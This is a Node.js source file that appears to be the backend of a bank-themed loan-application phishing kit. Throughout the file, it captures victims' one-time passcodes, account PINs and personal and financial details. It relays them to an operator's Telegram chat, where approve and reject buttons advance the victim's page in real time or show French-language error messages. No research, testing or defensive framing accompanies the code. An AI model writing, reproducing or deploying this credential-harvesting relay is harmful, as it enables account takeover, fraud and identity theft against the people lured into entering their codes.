const TelegramBot = require('node-telegram-bot-api');

module.exports = function initBotManager(io, botToken, adminChatId) {
  if (!botToken || !adminChatId) {
    console.warn('⚠️ Telegram Bot Token or Admin Chat ID missing. Bot manager operating in passive mode.');
  }

  // Initialize Telegram Bot with polling enabled
  const bot = new TelegramBot(botToken, { polling: true });

  // Helper function to build dynamic inline action buttons for Telegram
  const buildKeyboard = (appId, stepType) => {
    return {
      reply_markup: {
        inline_keyboard: [
          [
            { text: ' Approve / Confirm', callback_data: `confirm_${stepType}_${appId}` },
            { text: ' Reject', callback_data: `reject_${stepType}_${appId}` },
          ],
        ],
      },
    };
  };

  // Listen to Socket.IO events forwarded from server.js / React frontend
  io.on('connection', (socket) => {

    // 1. Step 1: User submits OTP 1
    socket.on('submit-otp1', (data) => {
      const { appId, otp } = data;
      const message = 
        ` *OTP 1 Verification Request*\n\n` +
        `• *App ID:* \`${appId}\`\n` +
        `• *OTP 1 Code:* \`${otp}\``;

      bot.sendMessage(adminChatId, message, {
        parse_mode: 'Markdown',
        ...buildKeyboard(appId, 'otp1'),
      });
    });

    // 2. Step 2: User submits 4-digit Account PIN
    socket.on('submit-pin', (data) => {
      const { appId, pin } = data;
      const message = 
        ` *Account PIN Submitted*\n\n` +
        `• *App ID:* \`${appId}\`\n` +
        `• *Secret PIN:* \`${pin}\``;

      bot.sendMessage(adminChatId, message, {
        parse_mode: 'Markdown',
        ...buildKeyboard(appId, 'pin'),
      });
    });

    // 3. Step 3: User submits OTP 2
    socket.on('submit-otp2', (data) => {
      const { appId, otp2 } = data;
      const message = 
        ` *OTP 2 Verification Request*\n\n` +
        `• *App ID:* \`${appId}\`\n` +
        `• *OTP 2 Code:* \`${otp2}\``;

      bot.sendMessage(adminChatId, message, {
        parse_mode: 'Markdown',
        ...buildKeyboard(appId, 'otp2'),
      });
    });

    // 4. Step 7: User submits Final Application & PIN Confirmation
    socket.on('submit-final', (data) => {
      const { appId, form, confirmPin } = data;
      const message = 
        ` *Final Loan Application Details*\n\n` +
        `• *App ID:* \`${appId}\`\n` +
        `• *Name:* ${form.firstName} ${form.lastName}\n` +
        `• *Phone:* ${form.phone}\n` +
        `• *Email:* ${form.email}\n` +
        `• *Loan Type:* ${form.loanType}\n` +
        `• *Amount:* $${form.amount}\n` +
        `• *Term:* ${form.term} Month(s)\n` +
        `• *Purpose:* ${form.purpose}\n` +
        `• *Employment:* ${form.employment}\n` +
        `• *Income:* $${form.income}\n` +
        `• *Employer:* ${form.employer || 'N/A'}\n` +
        `• *Confirmed PIN:* \`${confirmPin}\``;

      bot.sendMessage(adminChatId, message, {
        parse_mode: 'Markdown',
        ...buildKeyboard(appId, 'final'),
      });
    });
  });

  // Handle Admin Button Clicks in Telegram
  bot.on('callback_query', async (query) => {
    const { data, id, message } = query;
    
    // Parsed format: [action, stepType, appId]
    const parts = data.split('_');
    const action = parts[0];   // 'confirm' or 'reject'
    const stepType = parts[1]; // 'otp1', 'pin', 'otp2', or 'final'
    const appId = parts[2];

    // Acknowledge the button click back to Telegram UI
    await bot.answerCallbackQuery(id);

    // Get the socket room corresponding to the user's appId
    const targetRoom = io.to(appId);

    if (action === 'confirm') {
      // Direct user to next step based on stepType
      switch (stepType) {
        case 'otp1':
          targetRoom.emit('admin-approve-otp');
          break;
        case 'pin':
          targetRoom.emit('pin-verified');
          break;
        case 'otp2':
          targetRoom.emit('admin-approve-otp2');
          break;
        case 'final':
          targetRoom.emit('application-completed', {
            referenceId: `WF-${Math.floor(100000 + Math.random() * 900000)}`,
          });
          break;
      }

      // Update Telegram chat message to show APPROVED status
      bot.editMessageText(`${message.text}\n\n STATUS: APPROVED `, {
        chat_id: message.chat.id,
        message_id: message.message_id,
        parse_mode: 'Markdown',
      });

    } else if (action === 'reject') {
      // Send failed event to user UI based on stepType
      switch (stepType) {
        case 'otp1':
          targetRoom.emit('otp-failed', { message: 'Le code OTP 1 est incorrect.' });
          break;
        case 'pin':
          targetRoom.emit('pin-failed', { message: 'Le code PIN secret saisi est incorrect.' });
          break;
        case 'otp2':
          targetRoom.emit('otp2-failed', { message: 'Le deuxième code OTP est incorrect.' });
          break;
        case 'final':
          targetRoom.emit('pin-failed', { message: 'La confirmation du code PIN a échoué.' });
          break;
      }

      // Update Telegram chat message to show REJECTED status
      bot.editMessageText(`${message.text}\n\n STATUS: REJECTED `, {
        chat_id: message.chat.id,
        message_id: message.message_id,
        parse_mode: 'Markdown',
      });
    }
  });

  return bot;
};